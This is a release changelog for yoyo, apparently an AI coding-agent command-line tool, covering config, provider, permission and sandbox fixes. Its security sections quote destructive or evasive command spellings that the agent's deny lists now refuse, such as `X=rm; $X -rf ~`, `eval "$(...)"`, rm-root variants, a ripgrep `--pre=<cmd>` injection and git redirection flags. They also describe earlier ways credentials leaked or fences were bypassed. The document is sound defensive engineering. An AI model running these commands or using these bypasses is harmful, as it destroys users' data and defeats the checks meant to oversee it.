- **The temperature range follows the provider:** up to 2.0 where the vendor documents 0–2, 1.0 otherwise, read by the run, `/config set` and `config get` from one rule, so `/config set temperature` accepts only what the run would send (#1204, #1207). (For Claude 4.7 and later, see Fixed.)
- **GIF is no longer accepted by `/add`, `@path` or `--image`** (yoagent 0.27 refuses it), and every "supported formats" message comes from one list (#1143).

### Security

- **Provider requests no longer follow a cross-origin redirect with your API key** (`x-api-key`, `api-key`, `Authorization`, or a `headers` credential), on anthropic, azure, google and OpenAI-compatible providers (yoagent 0.27.8, pinned by a recording-stub test; #1181).
- **An untrusted project's `.yoyo.toml` `base_url` no longer receives your API key.** `base_url` is now a trust grant like `[permissions]`, hooks and MCP servers (#1179).
- **`config show` / `config get` no longer print credentials raw.** A key yoyo never reads has its value shown as `***` (a pasted `openai = "sk-…"` or a DSN with a password), and keys whose names contain a credential word stay masked; `max_tokens` is no longer masked (#1194, #1197, #1199).
- **Bash safety checks see more spellings:** `$(…)` and backticks inside double quotes (#1189), `GIT_DIR=` / `GIT_WORK_TREE=` glued to `$(` or a backtick (#1191), checks glued into `$(`, `(` or a backtick (#1193), and user deny rules against quoted or escaped command words. `/read` and `/plan` refuse `rm`, `rmdir`, `unlink` and `shred` (#1192). `echo "kill -9 1 at $(date)"` is judged the same as `echo "kill -9 1"` (#1196); a quoted mention inside a non-print command can still ask (#1210).

- **`ANTHROPIC_API_KEY` is no longer sent to non-Anthropic providers.** It used to be the fallback key for every provider whose own variable was unset, so with an Anthropic key in your shell, `--provider ollama`, `--provider custom --base-url ...`, `openai`, `bedrock`, `xai` and the rest sent it to that host as `Authorization: Bearer sk-ant-...` (in `-p`, the REPL and `yoyo review`). Now only `--provider anthropic` reads it. The generic `API_KEY` and a config-file `api_key` still apply to every provider. **If you relied on it:** a provider that needs a key and has none now stops with `No API key found` naming its own variable (e.g. `OPENAI_API_KEY`) instead of sending the wrong key and getting a 401; `ollama` and `custom` run with no key, `yoyo review` included (#1170).

### Fixed

- **A comment after a section header no longer drops the section.** `[directories] # keep out` followed by `deny = ["/tmp"]` is legal TOML, but yoyo only recognised a header line that ended in `]`, so the whole section was skipped: the deny list was never applied, and the new unknown-key warning blamed your `deny` line. Every section in `.yoyo.toml` (`[permissions]`, `[directories]`, `[mcp_servers.*]`, `[model_pricing.*]`) now reads a header with a trailing comment (#1174).
- **A config key yoyo never reads now gets a warning instead of silence.** `modle = "gpt-4o"` in `.yoyo.toml` used to be ignored without a word, so the run went to the default model while you believed you had picked gpt-4o. Every run now prints one stderr line per unread key or section, with the file, the line and a did-you-mean (for example "did you mean `model`?" or "did you mean `[permissions]`?"). It is a warning, not an error: a key from a newer yoyo or for your own tooling does not stop the run (#1171).
- **`--temperature` / `temperature = ...` no longer breaks Claude 4.7 and later.** Anthropic removed `temperature` for those models (including the default `claude-opus-5-5`, on Anthropic and on Bedrock), and every request that set it failed with HTTP 400 and no hint. yoyo now doesn't send it to them and prints one stderr note saying so; older models (e.g. `claude-haiku-4-5`) still get it. The install guide's example config no longer sets it (#1145).
- **The banner and `/git stage` no longer misread the first changed file.** When the first line of `git status` was an unstaged edit (` M Cargo.toml`), yoyo dropped its leading space: the banner said `1 staged, 1 modified` instead of `2 modified`, `/git stage` offered `argo.toml` (a path that doesn't exist), and a one-character filename vanished from the list. `/git status`, `/git branch` and `/diff`'s `--stat` summary also had their first line shifted left. yoyo now keeps git's output exactly as git prints it, except for the trailing newline (#1169).
- **An unparseable `.yoyo/memory.json` is no longer erased.** One trailing comma used to make the file read as empty, and the next `/remember` saved over every earlier memory. Now `/remember`, `/forget` and auto-remember refuse with the file, line and column (`not saved, nothing was written: … is not valid JSON: trailing comma at line 1 column 67`), and startup warns that project memories were not loaded. An absent file is still an empty store (#1216, still open).
- **More valid TOML is read the way TOML says.** A multi-line `deny = [ … ]` list in `[permissions]` or `[directories]` builds its fence; an inline table (`directories = { deny = [...] }`, or `fs = { command = "npx" }` under `[mcp_servers]`) is read; `[ directories ]` and dotted keys are headers and keys to every reader; a `#` inside a quoted value is not a comment; and a key under some `[section]` no longer overrides the top-level `model` / `provider` / `base_url` (#1177, #1178, #1180, #1182, #1184).
- `config get` / `config show` report the value the run actually uses (`model = ""` is unset, `thinking = "max"` runs as high, temperature after clamping), name a second home config file that is being ignored, and no longer list `~/.yoyo.toml` as its own shadow when you run from `$HOME`. `config get` with no key exits 2 (#1172, #1185, #1195, #1154).
- After a model refusal, the next request no longer fails with a 400 about `cache_control` on a thinking block (#1206, still open for the remaining cases).
- A checkpoint stop in the REPL (or piped with `--continue-on-silence`) is not undone by auto-continue (#1161).
- A peak-load rate limit is no longer mistaken for context overflow (yoyo now uses yoagent's classifier) (#1167). Google's and xAI's bad-key replies get the auth hint (#1163, #1165). The DNS hint matches reqwest's real error text (#1126).
- `-p` / piped API-error hints name `--provider` / `--model` instead of REPL slash commands, and the REPL billing hint names a command that really switches to a local model (#1128, #1139).
- A CA environment that loads no certificates (`SSL_CERT_FILE` missing, empty or not PEM) is refused with a message instead of a provider panic, and a panicked worker is no longer reported as "reply cut off" (#1138, #1142).
- **Bedrock:** runs with thinking on send an explicit `maxTokens` above the thinking budget, `/side` and `/architect` use the same `max_tokens` rule as the main agent, the picker stops offering `anthropic.claude-opus-4-7` (which ran on guessed limits), and the guessed-limits note stops claiming a cap that isn't sent (#1121, #1160, #1173, #1198, #1203).
- **Model lists:** dead or nonexistent Claude ids (`claude-sonnet-4-7`, `claude-sonnet-4-20250514`, the retiring `claude-sonnet-4-5`) are no longer offered, Claude context and output limits come from yoagent's table, the Gemini list matches Google's models page with limits from Google's own pages, OpenRouter Anthropic ids yoagent knows run on real limits in both spellings, other OpenRouter models get yoagent's vendor limits instead of a 128K / 4096 guess, and every provider default resolves through a preset or states why not (#1117, #1118, #1119, #1144, #1157; non-Claude ids are still being checked in #1147).
- **Shell verbs:** `/grep` reads every word after the pattern as a path, never a git revision (#1201); `yoyo map` names the backend that actually produced the symbols and no longer says "no supported source files" when every symbol is private (#1135); shell verbs print `yoyo <verb>` usage instead of `/verb` (#1127, #1155); `skill show|install|init` with no argument exit 2 (#1153); `goal set`, `init`, `skill init|install|search` and `risk snapshot` exit 1 when their write or fetch fails (#1137); an unknown dash-led word is refused for every verb and subcommand (`goal set --bogus` no longer saves the typo) (#1132, #1133, #1136); and a flag's value slot is no longer read as a flag (`yoyo --system --model x -p hi`) (#1114).
- The "treating unknown provider X as OpenAI-compatible" warning prints once per run, not five times (#1176). `--help` stops claiming `--max-tokens` defaults to 8192 (#1190).

### Added

- **Subdirectory instruction files.** The first time the model reads a file under a directory that has its own `YOYO.md` / `CLAUDE.md` / `AGENTS.md`, that file is loaded too (deny-listed directories excepted).
- **Long bash output keeps its end.** The bash tool keeps the head and the tail of long output, with the number of omitted bytes in the marker, so a build's final error is no longer cut away (#1159).
- **The partial-read guard reaches sub-agents.** yoagent's per-agent ReadLog is wired into `read_file` / `write_file` for the main agent and for every sub-agent and explore-agent (#1094, open for the never-read overwrite question).
- `/cost` prices through yoagent's price table first, and the yoyo rows it shadowed are gone (#1012).
- The docs say plainly that `-p` and piped yoyo approve every tool call (#1149).

### Dependencies

- yoagent 0.26.8 → 0.27.9. New: `tree-sitter` 0.25 and `tree-sitter-bash` 0.25 (bash parse tree), `toml` 1 (config), and `rustls-native-certs` 0.8 on Linux/BSD (the CA pre-flight, #1138).

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, comparing 0 rows (`deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-flash-vision-exp` and `deepseek-v4-pro` are registered divergences; `deepseek-r1`/`deepseek-v3` are not listed by models.dev, so nothing audits them).
- General sweep (run 2026-11-19): `price audit: SUMMARY compared 115, matched 54, drifted 48, cache_read_only 13, unpriced 69 of 184 catalogue rows (rel_tol 1%)`. **The 48 drifted rows are UNRECONCILED and owned by #1012** (23 at v0.4.0); every row is listed there. By provider: OpenAI 17, Google 14, Z.ai 8, DeepSeek 4, Mistral 3, Anthropic 1, xAI 1. 12 of the 48 differ only in the cache-write rate. Vendor pricing pages were not read for this release, and models.dev is community-maintained, so `/cost` figures for those models may be wrong in either direction. The 13 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.4.0] - 2026-11-04

Days 234–249. **Three defaults changed, and one of them can break a setup that worked.** MCP stdio servers and shell hooks now start with your provider API keys (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, …) unset, so a server or hook that silently relied on an inherited key will fail its own calls until you give it the key explicitly or set `YOYO_SUBPROCESS_ENV_SCRUB=0`. With no `--model`, `--provider openrouter` now runs `anthropic/claude-sonnet-5.5` (was `anthropic/claude-sonnet-4-6`) and `--provider google` runs `gemini-3.8-flash` (was `gemini-2.5-flash`). And yoyo now **refuses** what it used to ignore: an unknown flag, a mistyped `--provider`, or a numeric flag whose value doesn't parse exits 2 before anything is sent. Those are why this is a minor bump. The rest of the span is a data-loss guard on `write_file`, the GPT-6 openai default finally able to call tools, MCP servers that die (or survive Ctrl+C) honestly, and network errors that fail fast instead of retrying for a minute.

### Changed (defaults you will notice)

- **Provider keys are unset for MCP stdio servers and shell hooks.** A server from `--mcp` or `[mcp_servers.*]` (yours or a repo's `.yoyo.toml`), and every `[hooks]` command, starts without the provider credential variables; `GITHUB_TOKEN`/`GH_TOKEN` are kept. To give a server a key on purpose, put it in `[mcp_servers.<name>] env = { KEY = "..." }`; to turn the scrub off, `YOYO_SUBPROCESS_ENV_SCRUB=0` (or `false`; any other value, including a typo, keeps it on). The model's bash tool keeps the scrub opt-in (`YOYO_SUBPROCESS_ENV_SCRUB=1`); `/run`, `/bg` and `/watch` are not scrubbed. @yuanhao decided the MCP half on #1064 (#1064, hooks Day 238, MCP Day 248).
- **openrouter default:** `anthropic/claude-sonnet-5.5`, a dotted id OpenRouter actually lists (it has no dashed Anthropic ids). Every `anthropic/…` id on openrouter now gets the Anthropic preset's window, output limit and price instead of 128K / 4096 tokens (#1037). If you relied on the old default, pass `--model anthropic/claude-sonnet-4.6`, which also resolves to its preset now.
- **google default:** `gemini-3.8-flash` (was `gemini-2.5-flash`, which had no preset and ran on guessed limits); `gemini-3.0-pro`/`flash`, absent from Google's model page, left the known list (#1021). `GEMINI_API_KEY` alone now starts yoyo on google.
- **Unknown or malformed flags are refused, exit 2, nothing sent.** An unknown top-level flag names the nearest real one (`yoyo --modle claude-haiku-4-5 -p hi` → `unknown flag '--modle' (did you mean --model?)`); before, it printed a warning, ignored the flag and sent the request on the default model, and `yoyo log --bogus` sent "log" as a prompt and exited 0. Subcommand flags (`yoyo diff --stat`), anything after `--`, and a quoted prompt that starts with `-` are unchanged (#1109). A top-level `--` now ends flag parsing and every word after it reaches the prompt verbatim (#1110, #1112, #1113, #1114). Also refused: a mistyped `--provider` (did-you-mean; before, it sent the fallback key to `localhost:8080` for 80 s, #1103), `--max-tokens abc` / `--temperature hot` / `--max-turns x` / `--context-window big`, and a global flag placed before a subcommand (which used to turn the subcommand into a paid prompt).
- On `--provider openai`, the GPT-6 preset ids (`gpt-6-sol` — the openai default — `gpt-6-luna`, `gpt-6-astra`, `gpt-6.1-sol`) now go over OpenAI's Responses API (`/v1/responses`) instead of Chat Completions, so tool calling works on yoyo's default openai model. OpenAI documents that Chat Completions does not support function calling with GPT-6 Astra or GPT-6.1 Sol, and allows it for Sol and Luna only at `reasoning_effort: none`, which yoyo never sent. Every other openai id (`gpt-4o`, `gpt-5`, …) still uses Chat Completions. If you point `--provider openai` with a GPT-6 id at a third-party `--base-url`, that endpoint now needs `/responses`. Checked against a local stub server, not against a real OpenAI call. The GPT-6 sub-agent, `/side` and architect doors use the same wire.

### Added

- `write_file` refuses to overwrite an existing file the session has only partly read (read_file pages at 500 lines; writing "the whole file" back after page 1 silently deleted the rest). The refusal names the lines read and the two moves: read the rest with `offset`/`limit`, or `edit_file` in place. A page that output truncation cut in the middle no longer counts as read (#1094).
- Opt-in write fence: `YOYO_BLOCK_OUTSIDE_WRITES=1` refuses `write_file`/`edit_file` outside the launch directory, in every mode including `--yes`.
- An instruction file (CLAUDE.md, YOYO.md, …) over 150,000 bytes gets a loud stderr warning naming the file, its size and its token estimate (#1070).
- When a stdio MCP server dies mid-session its tools are withdrawn at the next turn, and the model (once) and you are told which server went away, instead of the model calling dead tools (#1041).
- `/cost`, `/tokens`, `--output-format json` and the `--cost-warn` tally count delegated sub-agent spend, on its own line beside the per-turn breakdown (#1073, #1108).

### Fixed

- **Argv.** The shell verbs refuse an unknown dash-led word instead of using it as an operand or ignoring it (exit 2, did-you-mean, nothing runs): `changelog`, `memories`, `docs`, `def`, `find`, `outline`, `grep` (#1111), `commit` (`--ammend` no longer goes into the commit message), `review` (a mistyped flag is no longer read as a file path or PR number, #1129; `yoyo review -- --quick` reviews the path `--quick`, #1130), and the verbs that take no flags.
- `yoyo diff` and `/diff` refuse a flag they do not know (`yoyo diff --cahced`) with the usage line and `unknown flag: --cahced`, exit 2, instead of dropping it and showing the unstaged + staged diff with exit 0. `--` is accepted as a path separator (#1107).
- **Shell wording.** `yoyo grep`, `yoyo def`, `yoyo outline` (#1127, partial), `yoyo goal`, `yoyo todo` and `yoyo watch` print their shell form, not the REPL's `/verb`; bare `yoyo run` now prints `usage: yoyo run <command>` instead of the REPL-only `usage: /run <command>  or  !<command>` (neither `/run` nor `!` works at a shell prompt). The same goes for `yoyo find`, `yoyo tree` (its usage line and its not-a-git-repository message) and `yoyo undo`. The REPL's `/run`, `/find`, `/tree` and `/undo` text is unchanged. Part of #1086; other shell verbs still print their slash form. `yoyo doctor`'s rows and footer give advice that works on the surface they are printed on (#1074, #1075, #1083), and its project-context row names instruction files the fence refused (#1045).
- **Network.** A DNS failure on an RFC 6761 reserved name (`.invalid`, `.test`, `.example`, `.localhost`) stops retrying (#1120); a refused connection to a loopback server fails in seconds and names the URL instead of 70 s of retries; `-p` network errors print a one-line summary without the REPL-only `/retry` advice (#1115). The 401 hint names where the key actually came from (`--api-key`, config, alias env var) (#1062), and a key passed with `--api-key` skips the first-run setup wizard.
- **Processes.** `/bg kill` and `/quit` stop a job's whole process group with SIGTERM, a 10 s grace (docker stop's default), then SIGKILL, and report what actually happened (#1077, #1080, #1081). `/run`, `!`, `/bg run`, `/watch` and the auto-check edit hook stop waiting on a backgrounded grandchild that holds the output pipe (#1063). Stdio MCP servers start in their own process group, so Ctrl+C no longer kills them (#1098), and every live server is closed on exit, bounded so a hung one can't block it (#1099). A bash command that times out returns the output it printed so far. `/spawn` no longer force-removes a worktree holding uncommitted work and its stale sweep skips worktrees whose worker still runs (#1057, #1097).
- **Deny list and bash guard.** With a deny list set, `eval "$(...)"` of a runtime-assembled command is refused (#1011), except `eval "$(<known env emitter> …)"` such as `ssh-agent` when the inner command passes the deny check (#1066). The rm-root guard tracks quotes across lines, so a quoted newline no longer splits a mention into a command (#1068, #1101); guard refusals no longer get a "try a simpler version" hint or a whole-prompt auto-retry.
- `yoyo ast` and `yoyo map` detect ast-grep only when the binary really is ast-grep; on Debian/Ubuntu `/usr/bin/sg` is util-linux's set-group command, which passed the old `--version` check (#1131). Shell `yoyo ast` exits nonzero when ast-grep is missing or the search errors.
- `--output-format json`/`stream-json` escape bidi, zero-width, C1 and DEL characters as `\uXXXX` (#1092).
- Auto-memory keeps the newest entries instead of freezing at its cap, stops saving content-free panic headers, and stored content-free entries no longer reach the system prompt (#1106).
- A Ctrl-C'd tool call reaches the model as "cancelled", with no failure hint (#1061). `yoyo undo --last-commit`/`--all` exit 1 when git refuses or outside a repository, and `--all` names what it could not revert (#1058, #1059, #1065). `/pr create` on a detached HEAD says so (#1072). `/grep` finds matches in a single file outside a git repo and searches each of several paths (#1087, #1091). Bare `yoyo run`, `tree`/`undo` usage errors exit 2 (#982).
- The no-config bedrock default `anthropic.claude-sonnet-4-6` runs on Anthropic's published limits, now from yoagent 0.26 presets (#1116, #1123).
- Images you attach yourself (`--image`, `/add`, `@path`) are now refused before reading if they are over 20 MB, the same limit (and the same "exactly 20 MB is allowed") as the agent's own `read_file`. Before, the whole file was loaded and base64-encoded: a 300 MB `--image` used 4.7 GB of memory, then the provider rejected the request anyway.
- Price table: exact rows for Google (gemini 3.x flash/pro, introductory rates billed by date, the >200K-prompt tier for gemini-3.1-pro-preview), xAI (by the endpoint yoyo calls), Mistral and Z.ai GLM, each checked against the vendor's pricing page (#1012, still open).
- yoagent 0.25.10 → 0.26.8.

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed (`deepseek-v4-pro` is a registered divergence; `deepseek-r1`/`deepseek-v3` are not listed by models.dev, so nothing audits them).
- General sweep (run 2026-11-04): `price audit: SUMMARY compared 114, matched 78, drifted 23, cache_read_only 13, unpriced 61 of 175 catalogue rows (rel_tol 1%)`. **The 23 drifted rows are UNRECONCILED and owned by #1012** (73 at v0.3.0). By provider: OpenAI 16 (gpt-4o-2024-05-13 and the gpt-5.x family billed at a shared 1.25/10 arm), Z.ai 5, DeepSeek 1, Mistral 1. `/cost` figures for those models may be wrong. The 13 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.3.0] - 2026-10-20

Days 219–234. **Two defaults changed, and you should know both before upgrading.** With no config, yoyo now runs `claude-opus-5-5` (was `claude-opus-4-6`), and in an interactive terminal `read_file`, `search` and `list_files` now **ask** before reading outside the directory you launched in. Those are why this is a minor bump. The rest of the span is fences that actually hold (`--deny-dir` at symlink targets, in startup loaders and in recursive search results; `/cd` honouring the new directory's deny lists), named pipes that no longer hang a session, and ~25 more shell subcommands that stop exiting 0 when they failed.

### Changed (defaults you will notice)

- **Outside-read fence on by default at a terminal.** In an interactive session, `read_file`, `search` and `list_files` ask before reaching outside the launch directory; a yes to a `read_file` covers that file's directory (not its subdirectories) for the rest of the session, and a no refuses only that call. Piped and scripted runs (no terminal on stdin) are unchanged: the fence stays off there. `YOYO_ASK_OUTSIDE_READS=0` turns it off everywhere; `=1` turns it on everywhere (with no terminal it refuses instead of asking). The fence anchors on the launch directory, not the live cwd, and fails closed if the cwd is unreadable (#879). @yuanhao confirmed this default in #1055 / Discussion #1048 (2026-10-21): on at a terminal, piped and CI runs unchanged, `YOYO_ASK_OUTSIDE_READS=0` to turn it off.
- **No-config default model is `claude-opus-5-5`** (was the superseded `claude-opus-4-6`): it has its own preset (1M window), is priced in yoagent's bundled table, and its default request fits the output maximum. `--help` now derives the default instead of restating it. `--provider openai` with no model defaults to `gpt-6-sol` instead of `gpt-5` (#1037).
- **A malformed `.yoyo.toml` is refused.** An unterminated quote or unclosed `[` header now stops agent entry points (REPL, `-p`, piped, `yoyo review`) with one error naming file:line and the fix, exit 2, before any provider call. Before, the stray quote went into the value (e.g. a model id that 404s) with exit 0 (#1034, #1036).
- yoagent 0.24.1 → 0.25.10 (#996, #1007, #1039 and semver patch bumps). 0.24.2 is a security release: a `search` pattern starting with `-` (e.g. `--pre=<cmd>`, which made ripgrep run a command) is searched as a literal. Sub-agent bash now kills its whole process group on timeout or cancel; on Unix the terminal's Ctrl+C reaches a sub-agent's command through the run's cancel instead of directly. Model prices are opt-in upstream and yoyo enables yoagent's bundled table itself, so `/cost` reads the same preset prices.
- A single prompt is no longer silently stopped at 1,000,000 cumulative tokens or after 10 minutes of wall clock (inherited yoagent defaults); it is bounded by `--max-turns` (default 200) and loop detection (#999). Sub-agents keep yoagent's caps.
- An MCP stdio server whose tool names collide with a builtin (e.g. `@modelcontextprotocol/server-filesystem` on `read_file`/`write_file`) is now connected with its tools renamed `<prefix>__<tool>` instead of being skipped (#1041).

### Security

- `--allow-dir` symlink escapes closed, and a dangling-symlink `--allow-dir`/`--deny-dir` entry resolves the same way before and after its target is created (#996, #998).
- `--deny-dir`/`--allow-dir` are honoured at the resolved target by everything that feeds the provider before turn one: project instruction files (CLAUDE.md, AGENTS.md, …), `.yoyo/goal.md`, `.yoyo/memory.json`, the repo map, and a skills dir symlinked into a denied folder; and by `@path` mentions, `/add`, `/explain` and `--image` (#1002). `--safe-mode` now also skips `.yoyo/goal.md` and says so on stderr.
- `--deny-dir` now fences the **results** of a recursive `search`/`list_files`, not just its path argument (#1022). A ripgrep config file (`RIPGREP_CONFIG_PATH`) can no longer change what a fenced search returns, and the "(N matches)" footer counts only what the fence let through (#1023).
- `permissions.deny` checks every command segment with leading assignments stripped, and refuses an indirect command word (`X=rm; $X -rf ~`, `eval`) when a deny list exists (#1010).
- After `/cd`: the new directory's `[directories]` deny and allow narrow the file-tool fence (for `@`-mentions, `/add`, `/explain`, `--image`, `/rename`, auto-attached context, the repo map's fence check and `/spawn`'s instruction loader too); the launch project's `[permissions] allow` no longer auto-approves commands in the new directory, and its hooks stop firing there (restored on `/cd` back); `/permissions` shows the `/cd`-appended deny entries; `/cd` back home no longer re-appends or re-announces the launch deny list, nor warns that its own `.yoyo.toml` is not applied; and `/cd` into a trusted dir no longer claims its MCP servers, allow and hooks "are live here" (none of them load; reloading is #1040) (#869, #1032, #1042).
- `/context` and `/doctor` list instruction files through the same fence the loader uses (#1043).

### Added

- `--no-hints` flag and `hints = false` config key turn off the contextual REPL hints (Discussion #420).
- `retry_after_partial = true` (config key, default off): a transient error after text has streamed to a pipe retries instead of ending the run, at the cost of a duplicated partial on stdout (#997).
- `/todo` lists are saved with the session and restored on resume (#682).
- Claude Haiku 5.5, Sonnet 5.5 and Opus 5.5 / Fable 5.1 get their own preset windows and prices (before, several were billed as an older sibling); `/cost` prices Haiku 5.5 prompts above its context tier at the tier rate; `/model info` reads the context window from the preset. GPT-6 Astra/Sol/Luna and gpt-6.1-sol, gemini-4-argon, gemini-3.8-flash, grok-4.7 and mistral-large-4 use yoagent's priced presets instead of generic defaults (#1003, #1021, #1037).
- An OpenAI-compatible model id with no preset says it is running on guessed limits (128K window, `max_tokens` 4096) (#1019, #1020: no false "declared output ceiling" warning where no preset declares one).

### Fixed

- **Pipes and signals.** `-p` interrupted by Ctrl+C exits 130 with `(interrupted)` on stderr (#993). `-p` to a pipe uses yoagent's retry-safe events, so a mid-stream retry that succeeds prints one answer and exits 0 (#991). Held text is flushed on SIGTERM (#1015), SIGHUP (exit 129), SIGQUIT (exit 131), a panic, and an event stream that closes mid-attempt (#1016). `yoyo -p` exits promptly when a backgrounded grandchild of the bash tool keeps the output pipe open (#1049). A reply cut off at the output-token limit now says so on stderr.
- **Named pipes no longer hang.** `read_file`, `/add`, the write_file diff preview, and startup reads of instruction files, `.yoyo.toml`, `.yoyo/goal.md`, `.yoyo/memory.json`, `system_file`, the `--continue` session file and the trusted-dirs store refuse or skip a FIFO/device with a warning instead of blocking (#1047, #1052). `yoyo config get/show` no longer hang either.
- **A read failure is no longer an empty file to write over.** `/config set`, `/todo board` evidence and the trusted-dirs store used to treat an unreadable file (e.g. invalid UTF-8) as empty and overwrite it; now only a missing file starts empty, and anything else is an error that leaves the file untouched (#1053).
- **Shell subcommands that fail now exit nonzero** (#982 slices): `yoyo lint` (linter's own code) and `yoyo health` (1 when any check failed); `diff`/`blame` outside a git repo or on a bad rev or missing file; `commit` when nothing was committed; `grep` when the path is missing or unreadable (instead of "No matches found."); `find` when a directory in the walk could not be read; `map` on a missing path; `index <path>` (it reported the cwd); `config show` when the config can't be read; usage errors and unknown verbs in `tree`, `undo`, `def`, `outline`, bare `grep`/`blame`/`docs`/`watch`/`ast`, `risk`, `skill`, `goal`, `todo`, `config`, `lint`; refusals that need an interactive session; and stray arguments to `status`, `version`, `memories`, `permissions`, `security`, `evolution`, `init` (which no longer writes YOYO.md on a typo), `doctor`, `update`, `help` (`yoyo help <command>` prints that topic) and `health` exit 2. #982 stays open.
- **Quoted arguments mean what you typed** (#1008, #1009): `yoyo commit "two words"` commits without literal quotes; `yoyo run "echo a b"` runs the command line; `yoyo find` refuses extra positional args instead of folding them into the pattern; `yoyo blame` and `yoyo map` find a path with a space.
- `yoyo setup` with non-terminal stdin refuses (exit 2, writes nothing) instead of writing `.yoyo.toml` and claiming "Starting yoyo..." (#1024).
- A bad numeric value in `.yoyo.toml` (`max_tokens`, `temperature`, `max_turns`, `context_window`), a typo'd `cost_warn_usd` / `--cost-warn` / `YOYO_COST_WARN_USD`, and a bad `max_auto_continues` warn on stderr instead of silently using the default or disabling the feature (#1028, #1030).
- `edit_file` on a CRLF file: a multi-line `old_text` written with `\n` matches, and the file keeps its CRLF endings.
- `StreamingBashTool` kills the whole process group on timeout/cancel, not just `bash`.
- A sub-agent cancelled by Ctrl+C is reported as cancelled, not as a failure, and is no longer re-run on the fallback model.
- Streamed markdown no longer shows `##` heading markers or leaks `**` after a list or quote marker; output streamed in pieces matches the same text rendered whole (#1029).
- `--print-system-prompt` no longer demands an API key.
- `yoyo --version` on a crates.io install shows the published commit (from `.cargo_vcs_info.json`), never `dev` (#994); local builds rerun build.rs on new commits so the hash is not stale (#995).

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, 3 rows compared.
- General sweep (run 2026-10-20): `price audit: SUMMARY compared 115, matched 29, drifted 73, cache_read_only 13, unpriced 66 of 181 catalogue rows (rel_tol 1%)`. **The 73 drifted rows are UNRECONCILED and owned by #1012** (75 on 2026-10-11, so 2 fewer; the table was not edited in this release). By provider: Google 24, OpenAI 20, Z.ai 13, Mistral 9, xAI 6, DeepSeek 1. `/cost` figures for those models may be wrong. The 13 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.2.0] - 2026-10-05

Days 213–219. **If you run `--yes` with a `--deny` list, take this release.** In 0.1.19, `yoyo --yes --deny "echo BLOCKED_ZZ"` still ran `echo BLOCKED_ZZ`. The minor bump is for two new flags (`--save-session`, `--continue-strict`). The rest is mostly exit codes and stdout that tell the truth: more shell subcommands exit nonzero when they fail, and a pipe gets one answer instead of a retried attempt spliced into it.

### Security

- A user `deny` pattern (`--deny`, `.yoyo.toml` `[permissions] deny`) now blocks bash on every approval path. Before, `yoyo --yes --deny "echo BLOCKED_ZZ"` ran `echo BLOCKED_ZZ` (measured: `Exit code: 0`). Answering `a` (always) once also skipped every later deny check. And a command the safety analyzer flags (e.g. `git push --force`) was matched against the decorated warning text instead of the command, so `deny = ["git push --force*"]` prompted instead of refusing. Deny is now checked once, on the raw command, inside the bash tool, before any prompt or auto-approval. `allow` and `--yes` behave as before for commands no deny pattern matches. File-path deny for `write_file`/`edit_file` is unchanged.
- Sub-agent and explore-agent bash now follows the same rules as the parent's: the user's `permissions.deny`, the hard deny list, and a refusal for anything the parent would have asked the user to confirm. Under a worktree-pinned parent, the child's bash also runs inside the pin and refuses git redirection escapes (`git -C`, `--git-dir`, `--work-tree`) (#977).
- The hard deny list matches commands instead of substrings. A recursive delete of a build directory under `/tmp`, and prose that merely mentions a pattern (a grep, an echo, a commit message), are no longer refused. Recursive deletes of the root or home directory are refused in every flag spelling (`-fr`, `-r -f`, `-Rf`, `--no-preserve-root`); before, several of those spellings got through. The safety analyzer's rm check also catches a tab after `rm`, a backslash-escaped `\rm`, and a quoted `'rm'`.
- `/cd` now applies the new directory's `[permissions] deny` patterns: they are added to the session's deny list and enforced on bash, in the agent and in sub-agents, for the rest of the session. The list only grows (`/cd`-ing back removes nothing). Deny applies to bash only; file tools never read it, and `/run`, `!` and background jobs do not check it. Everything else in the new directory's config (`allow`, `[directories]`, hooks, MCP servers, skills) is still **not** reloaded, and `/cd` prints a yellow `⚠ warning:` (plain: `warning:`) naming what it skipped, never hidden by quiet mode (#869 stays open).

### Added

- New `--save-session <path>` flag: after a `-p` or piped run, yoyo writes the session to `<path>` (the same JSON `/save` writes, loadable with `/load`), including when the turn failed. It never creates missing directories. An unwritable path prints `error: --save-session: could not write <path>: <reason>` and exits non-zero, keeping the turn's own failure code if it already had one (#978). Without the flag nothing changes.
- New `--continue-strict` flag: like `--continue`, but a missing or unparsable session file exits 1 before any model call, instead of warning and silently starting over with exit 0 (#979). Plain `--continue` is unchanged.
- `--output-format stream-json` writes `{"type":"sessionRestored","messages":N}` right after `agentStart` when a session was restored (#979).

### Fixed

- **A pipe gets one answer.** When stdout is not a terminal and a turn dies after text has already streamed, yoyo no longer retries and re-streams the partial answer (before: the same partial text up to six times). It exits nonzero with the original error and one stderr line saying why; rerun the command. A terminal, and a turn that dies before any text, retry as before (#976). The same rule now covers yoagent's own internal provider retry on the plain `-p` text path, which had spliced a dead attempt's text into stdout (`PARTIAL_\n\nPONG\n`, exit 0) (#989). `--output-format stream-json` is unchanged on purpose: its NDJSON closes the dead attempt in band, so the reader can tell the attempts apart.
- The terminal bell no longer writes `0x07` bytes onto stdout when stdout is not a terminal. The bell goes to stdout only when stdout is a tty and not reserved for the payload; otherwise to stderr when stderr is a terminal, and it is dropped when neither is (#976).
- Plain `yoyo -p "..."` and piped stdin without `--print` no longer wrap the answer in blank lines. Measured before: `yoyo -p "Reply with exactly: PONG"` printed `\n\n\nPONG\n\n`. It now prints `PONG\n`. Leading whitespace-only lines are dropped (the `--print` rule, indentation kept), the answer ends with exactly one newline, and blank lines inside the answer are kept byte-for-byte. The REPL, `--print` and `--output-format json`/`stream-json` are unchanged.
- Models whose provider preset carries no price now fall back to yoyo's own price table instead of being costed at $0 in `/cost`.
- Shell subcommands that print a failure now exit nonzero, so a script or CI step can tell (#982 slices):
  - `yoyo test` and `yoyo run` return the child's real status (a failing `cargo test` gives 101; `yoyo run false` gives 1; nothing ran gives 1).
  - `yoyo diff`, `yoyo commit`, `yoyo blame`, `yoyo changelog`, `yoyo evolution` and `yoyo tree` exit 1 outside a git repository.
  - `yoyo lint` and `yoyo health` exit 1 when no project is found.
  - `yoyo model <unknown>` exits 2; `yoyo skill show <missing>` exits 1.
  - `yoyo docs <missing>` exits 1 (also when docs.rs is unreachable), and it no longer prints a green ✓ for a crate or item docs.rs 404s: it decides on the HTTP status, not the page text.
